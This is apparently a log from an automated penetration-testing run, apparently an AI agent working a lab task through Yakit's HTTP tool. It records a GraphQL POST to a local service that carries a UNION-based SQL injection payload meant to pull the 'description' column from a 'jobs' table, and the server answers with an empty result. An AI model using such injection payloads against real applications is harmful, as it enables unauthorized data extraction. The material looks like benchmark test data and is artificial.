# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: sqli_union_extract_description
- **Call ID**: 3Iiaz0XXuLVf5ggp2boFqMuwtyF

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'''' UNION SELECT id,2,description,4 FROM jobs-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (332 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 100

{"query":"{ jobs(jobType: \"normal'' UNION SELECT id,2,description,4 FROM jobs-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 2.554µs, connect: 1.866705ms, server: 6.386663ms, total: 8.789028ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] request packet [size:332] saved to /home/djx/yakit-projects/temp/http-request-154733480.txt
[info] response packet [size:147] saved to /home/djx/yakit-projects/temp/http-response-4108670423.txt
[info] response packet (147 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:08:20 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}
``````````

## STDERR

(empty)
